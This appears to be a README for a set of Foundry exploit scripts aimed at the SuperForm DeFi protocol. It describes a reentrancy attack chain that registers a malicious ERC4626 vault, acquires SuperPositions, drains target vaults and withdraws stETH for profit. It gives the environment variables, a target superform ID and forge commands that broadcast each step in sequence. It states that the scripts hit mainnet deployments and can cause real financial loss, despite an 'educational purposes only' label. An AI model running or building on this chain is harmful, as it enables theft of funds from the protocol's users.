# SuperForm Exploit Scripts

This directory contains organized, modular scripts for exploiting SuperForm protocol vulnerabilities. Each folder focuses on a specific aspect of the exploit chain.

## Directory Structure

### 📁 `vault_creation/`
Scripts for creating malicious ERC4626-compliant vaults and supporting infrastructure.

- `CreateMaliciousERC4626Vault.s.sol` - Deploy malicious token, accounting, and vault contracts

### 📁 `superform_registration/`
Scripts for registering malicious vaults as SuperForms in the protocol.

- `RegisterVaultAsSuperform.s.sol` - Register vault with SuperForm factory and configure protocol integration

### 📁 `deposit_exploits/`
Scripts for the deposit phase - getting initial SuperPositions.

- `DepositToGetSuperPositions.s.sol` - Deposit tokens to receive SuperPositions from malicious vault

### 📁 `reentrancy_exploits/`
Core exploitation scripts using reentrancy vulnerabilities.

- `ReentrancySuperPositionDrain.s.sol` - Execute reentrancy attack to drain target vaults via SuperPosition manipulation

### 📁 `withdrawal_exploits/`
Scripts for converting exploited SuperPositions back to assets.

- `WithdrawSuperPositions.s.sol` - Redeem SuperPositions for underlying stETH tokens

### 📁 `flash_loan_integration/`
Advanced scripts integrating flash loans for maximum exploitation.

### 📁 `full_exploits/`
Complete end-to-end exploit chains combining all phases.

## Usage

1. **Set Environment Variables:**
```bash
export TOKEN_ADDRESS=0x...
export VAULT_ADDRESS=0x...
export SUPERFORM_ID=...
export TARGET_SUPERFORM_ID=6277101737415753303494463254943603386773776006977025261621
```

2. **Run Scripts in Sequence:**
```bash
# 1. Create malicious vault
forge script scripts/vault_creation/CreateMaliciousERC4626Vault.s.sol --rpc-url $RPC_URL --broadcast

# 2. Register as SuperForm
forge script scripts/superform_registration/RegisterVaultAsSuperform.s.sol --rpc-url $RPC_URL --broadcast

# 3. Get initial SuperPositions
forge script scripts/deposit_exploits/DepositToGetSuperPositions.s.sol --rpc-url $RPC_URL --broadcast

# 4. Execute reentrancy drain
forge script scripts/reentrancy_exploits/ReentrancySuperPositionDrain.s.sol --rpc-url $RPC_URL --broadcast

# 5. Withdraw drained assets
forge script scripts/withdrawal_exploits/WithdrawSuperPositions.s.sol --rpc-url $RPC_URL --broadcast
```

## Key Exploit Phases

### Phase 1: Infrastructure Setup
- Deploy malicious ERC4626 vault and token
- Register vault as SuperForm
- Configure vault targeting

### Phase 2: Position Acquisition
- Deposit tokens to malicious vault
- Convert vault shares to SuperPositions
- Establish attacker's position in protocol

### Phase 3: Reentrancy Exploitation
- Trigger withdrawal from malicious vault
- Execute reentrancy before state updates
- Manipulate SuperPosition minting to drain targets

### Phase 4: Asset Extraction
- Redeem exploited SuperPositions
- Convert back to underlying assets (stETH)
- Realize profits

## Security Notes

⚠️ **These scripts demonstrate protocol vulnerabilities for educational purposes only.**

- All exploits target testnet/mainnet deployments
- Scripts use real protocol contracts and can cause actual financial impact
- Environment variables must be properly configured
- Private keys should never be hardcoded

## Success Metrics

The exploit is successful when:
- ✅ Malicious vault registered as legitimate SuperForm
- ✅ Reentrancy executes before state updates
- ✅ Target vault SuperPositions created unauthorized
- ✅ stETH extracted from drained vaults
- ✅ No cheating or artificial state manipulation used